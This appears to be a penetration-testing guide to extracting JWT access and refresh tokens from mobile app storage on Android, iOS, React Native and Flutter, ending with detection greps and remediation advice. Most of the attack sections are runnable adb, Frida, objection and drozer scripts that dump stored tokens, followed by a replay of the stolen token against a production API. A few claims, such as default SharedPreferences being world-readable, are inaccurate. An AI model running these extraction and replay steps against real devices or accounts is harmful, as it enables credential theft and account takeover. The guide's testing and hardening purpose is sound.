# Extracting JWTs from Mobile Application Storage

Mobile applications routinely cache JWTs (access tokens, refresh tokens, ID tokens) on-device for re-use across launches. Extraction yields long-lived bearer credentials that can be replayed against API from any HTTP client — bypassing app-bound restrictions, biometric gates, and certificate pinning. This document covers four most common stores: Android `SharedPreferences`, Android Keystore, iOS Keychain, React Native `AsyncStorage`, and Flutter `flutter_secure_storage`.

## Android — `SharedPreferences` (plaintext)

Default `SharedPreferences` writes world-readable XML file under `/data/data/<pkg>/shared_prefs/`. On rooted device, file is readable directly; without root, `adb backup` against app whose manifest lacks `android:allowBackup="false"` extracts same file.

**Locate token-bearing files:**

```bash
adb shell run-as com.target.app ls /data/data/com.target.app/shared_prefs/
adb shell run-as com.target.app cat /data/data/com.target.app/shared_prefs/auth.xml
```

Look for keys named `access_token`, `id_token`, `refresh_token`, `bearer`, `jwt`, or framework-specific names (`okta-token-storage`, `auth0_credentials`).

**`adb backup` extraction (no root, allowBackup=true):**

```bash
adb backup -f app.ab -noapk com.target.app
dd if=app.ab bs=1 skip=24 | python -c "import zlib,sys; sys.stdout.buffer.write(zlib.decompress(sys.stdin.buffer.read()))" | tar xvf -
grep -r "eyJ" apps/com.target.app/sp/
```

Base64url prefix `eyJ` reliably identifies JWT headers (`{"alg"...`).

## Android — `EncryptedSharedPreferences` and Keystore

When apps use `androidx.security.crypto.EncryptedSharedPreferences`, master key sits in hardware-backed Keystore and prefs file holds AES-GCM ciphertext. Direct file extraction yields ciphertext only — but encryption is bound to *app*, not user, so any code running as app can decrypt.

**Frida bypass — read decrypted values via library API:**

```javascript
Java.perform(function () {
    var ESP = Java.use("androidx.security.crypto.EncryptedSharedPreferences");
    var File = Java.use("java.io.File");
    var ctx = Java.use("android.app.ActivityThread").currentApplication().getApplicationContext();
    var masterKey = Java.use("androidx.security.crypto.MasterKey$Builder")
        .$new(ctx)
        .setKeyScheme(Java.use("androidx.security.crypto.MasterKey$KeyScheme").AES256_GCM)
        .build();
    var prefs = ESP.create(ctx, "auth_prefs", masterKey,
        Java.use("androidx.security.crypto.EncryptedSharedPreferences$PrefKeyEncryptionScheme").AES256_SIV,
        Java.use("androidx.security.crypto.EncryptedSharedPreferences$PrefValueEncryptionScheme").AES256_GCM);
    var entries = prefs.getAll().entrySet().toArray();
    entries.forEach(function (e) { console.log(e.toString()); });
});
```

```bash
frida -U -f com.target.app -l dump_esp.js --no-pause
```

**objection one-liner (lazy alternative):**

```bash
objection -g com.target.app explore
android keystore list
android shared_preferences list
android shared_preferences get auth_prefs access_token
```

**drozer (legacy but still useful for content provider exposure):**

```bash
drozer console connect
run app.provider.info -a com.target.app
run app.provider.read content://com.target.app.provider/auth
```

## iOS — Keychain `kSecAttrAccessible` Levels

IOS Keychain entries carry accessibility attribute that controls *when* entry is decryptable. Several values expose tokens to attackers with brief device access:

| Attribute | Decryptable when | Risk |
|-----------|------------------|------|
| `kSecAttrAccessibleAlways` | Anytime, even locked | Extractable by any process while device is on; *deprecated, still seen* |
| `kSecAttrAccessibleAlwaysThisDeviceOnly` | Anytime, locked | Survives backup restore restrictions but still always readable |
| `kSecAttrAccessibleAfterFirstUnlock` | After first unlock since boot | Readable for entire uptime once user unlocks once — typical "background sync" tokens |
| `kSecAttrAccessibleAfterFirstUnlockThisDeviceOnly` | Same as above, no iCloud sync | Same risk profile |
| `kSecAttrAccessibleWhenUnlocked` | Only while device is unlocked | Lower risk |
| `kSecAttrAccessibleWhenUnlockedThisDeviceOnly` | Same | Lower risk |
| `kSecAttrAccessiblePasscodeSetThisDeviceOnly` | Requires passcode set | Lowest |

`AfterFirstUnlock` is dangerous default that most mobile SDKs (Auth0, Firebase, Microsoft MSAL, AWS Amplify) historically used for refresh tokens to enable background refresh.

**objection extraction (jailbroken iOS or simulator):**

```bash
objection -g com.target.app explore
ios keychain dump
ios keychain dump --json out.json
```

Output annotates each item with its accessibility constant — flag any token entry not at `WhenUnlocked` or stricter.

**Frida hook — log Keychain reads at runtime:**

```javascript
var SecItemCopyMatching = new NativeFunction(
    Module.findExportByName("Security", "SecItemCopyMatching"),
    "int", ["pointer", "pointer"]);
Interceptor.attach(SecItemCopyMatching, {
    onEnter: function (args) {
        console.log("Keychain query:", ObjC.Object(args[0]).toString());
    }
});
```

## React Native — `AsyncStorage` (plaintext)

`@react-native-async-storage/async-storage` is wrapper over `SharedPreferences` (Android) and plaintext SQLite DB at `Library/Application Support/<bundle>/RKStorage` (iOS). Many React Native auth libraries (e.g., older `react-native-app-auth` examples) write tokens here unmodified.

**Extract on Android:**

```bash
adb shell run-as com.target.app cat /data/data/com.target.app/databases/RKStorage
strings RKStorage | grep -E "eyJ[A-Za-z0-9_-]{10,}"
```

**Extract on iOS (jailbroken):**

```bash
scp root@device:/var/mobile/Containers/Data/Application/<UUID>/Library/Application\ Support/<bundle>/RKStorage .
sqlite3 RKStorage 'select * from catalystLocalStorage;'
```

## Flutter — `flutter_secure_storage`

Package wraps `EncryptedSharedPreferences` (Android) and Keychain (iOS). Android default uses `AES/GCM/NoPadding` with master key in Keystore — same Frida extraction as above. IOS default uses `kSecAttrAccessibleWhenPasscodeSetThisDeviceOnly` *only if `IOSOptions.accessibility` is set*; otherwise falls back to `kSecAttrAccessibleAfterFirstUnlock`.

**Detection — decompile and check `IOSOptions`:**

```bash
flutter build ios --release --no-codesign
strings build/ios/Release-iphoneos/Runner.app/Frameworks/App.framework/App | grep -E "kSecAttrAccessible|FlutterSecureStorage"
```

If app does not explicitly pass `IOSOptions(accessibility: KeychainAccessibility.passcode)`, entries are extractable after first unlock.

**Frida — dump on iOS by hooking `FlutterSecureStorage` channel:**

```javascript
ObjC.classes.FlutterSecureStorage["- read:"].implementation = function (key) {
    var val = this.read_(key);
    console.log("flutter_secure_storage read:", key, "→", val);
    return val;
};
```

## Replay Extracted Token

Once JWT is recovered, replay it from any HTTP client against production API to demonstrate impact:

```http
GET /api/v1/me HTTP/2
Host: api.target.example.com
Authorization: Bearer <extracted-jwt>
```

Successful 200 outside mobile app context confirms token is not bound to device attestation, app integrity (Play Integrity / DeviceCheck), or per-request DPoP.

## Detection Heuristics for Static Review

Grep decompiled APK / IPA for token-handling APIs:

```bash
# Android — look for plaintext SharedPreferences usage
jadx -d out target.apk
grep -rE 'getSharedPreferences\(.*MODE_PRIVATE\)' out/sources | grep -iE 'token|auth|jwt'

# iOS — Keychain accessibility constants
class-dump -H Target.app/Target -o headers
grep -rE 'kSecAttrAccessible(Always|AfterFirstUnlock)\b' headers
```

## Remediation Reference

- Android: `EncryptedSharedPreferences` + `MasterKey.KeyScheme.AES256_GCM`; set `android:allowBackup="false"` in manifest.
- iOS: Keychain with `kSecAttrAccessibleWhenPasscodeSetThisDeviceOnly` and `kSecAttrAccessControl` requiring biometric.
- React Native: replace `AsyncStorage` with `react-native-keychain` configured for `BIOMETRY_ANY` access control.
- Flutter: pass `IOSOptions(accessibility: KeychainAccessibility.passcode_secure)` and `AndroidOptions(encryptedSharedPreferences: true)`.
- Bind tokens to device via DPoP (RFC 9449) so extracted token is unusable without matching device-resident key.
- Add Play Integrity / App Attest checks on token-issuance and high-value API calls.

## References

- [OWASP MASTG — Local Data Storage on Android](https://mas.owasp.org/MASTG/Android/0x05d-Testing-Data-Storage/)
- [OWASP MASTG — Local Data Storage on iOS](https://mas.owasp.org/MASTG/iOS/0x06d-Testing-Data-Storage/)
- [Android `EncryptedSharedPreferences`](https://developer.android.com/reference/androidx/security/crypto/EncryptedSharedPreferences)
- [Apple — Keychain Item Accessibility](https://developer.apple.com/documentation/security/ksecattraccessible)
- [`flutter_secure_storage` IOSOptions](https://pub.dev/packages/flutter_secure_storage)
